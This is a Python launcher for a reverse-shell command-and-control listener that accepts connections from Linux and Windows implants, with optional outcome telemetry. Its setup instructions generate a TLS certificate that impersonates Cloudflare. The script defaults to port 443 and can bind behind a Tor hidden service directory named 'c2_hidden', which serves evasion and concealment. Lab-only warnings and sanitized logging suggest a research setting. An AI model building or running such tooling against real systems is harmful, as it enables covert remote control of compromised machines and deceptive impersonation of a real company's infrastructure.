#!/usr/bin/env python3
"""WSS/WS reverse-shell listener (Windows ERS-W) with outcome telemetry.

Works with both ERS (Linux) and ERS-W (Windows) implants.  Like the Linux
listener it records sanitized session events only; command text and raw
output never reach the telemetry file.

Setup::

    openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:prime256v1 \\
      -keyout key.pem -out cert.pem -days 730 -nodes \\
      -subj '/C=US/ST=California/O=Cloudflare Inc/CN=cdn-wss.cloudflare.com'
    pip install websockets
    python3 listener.py [port] [--notls]
"""

from __future__ import annotations

import argparse
import asyncio
import os
import sys
from pathlib import Path

PROJECT_ROOT = Path(__file__).resolve().parents[1]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

try:
    from analysis.bridge import ListenerConfig, run_listener
except ImportError as exc:  # pragma: no cover - dependency hint
    print(f"[!] cannot import analysis package: {exc}")
    print("    Run from the repository root or keep the analysis/ directory beside ERS-W/.")
    sys.exit(1)

ONION_HOSTNAME = Path("/var/lib/tor/c2_hidden/hostname")


def parse_args(argv: list[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="ERS-W listener with outcome telemetry")
    parser.add_argument("port", nargs="?", type=int, default=443, help="listen port (default 443)")
    parser.add_argument("--host", default=None,
                        help="bind address (default: 127.0.0.1 behind Tor, else 0.0.0.0)")
    parser.add_argument("--cert", default="cert.pem", help="TLS certificate path")
    parser.add_argument("--key", default="key.pem", help="TLS private key path")
    parser.add_argument("--notls", action="store_true", help="serve plain ws:// (lab only)")
    parser.add_argument("--token", default=os.environ.get("ERS_LISTENER_TOKEN"),
                        help="require 'Authorization: Bearer <token>' (or set ERS_LISTENER_TOKEN)")
    parser.add_argument("--run-id", default=None, help="opaque run identifier for telemetry")
    parser.add_argument("--telemetry-dir", default=None, help="telemetry root directory")
    parser.add_argument("--no-telemetry", action="store_true", help="disable JSONL recording")
    return parser.parse_args(argv)


def resolve_host(explicit: str | None) -> str:
    if explicit:
        return explicit
    return "127.0.0.1" if ONION_HOSTNAME.exists() else "0.0.0.0"


def main(argv: list[str] | None = None) -> None:
    args = parse_args(argv)
    host = resolve_host(args.host)
    if args.notls and host == "0.0.0.0":
        print("[!] WARNING: plain ws:// on all interfaces is for isolated labs only.")

    config = ListenerConfig(
        host=host,
        port=args.port,
        cert=None if args.notls else args.cert,
        key=None if args.notls else args.key,
        token=args.token,
        telemetry=not args.no_telemetry,
        run_id=args.run_id,
        telemetry_dir=args.telemetry_dir,
    )
    try:
        asyncio.run(run_listener(config))
    except KeyboardInterrupt:
        print("\n[*] Listener stopped.")


if __name__ == "__main__":
    main()
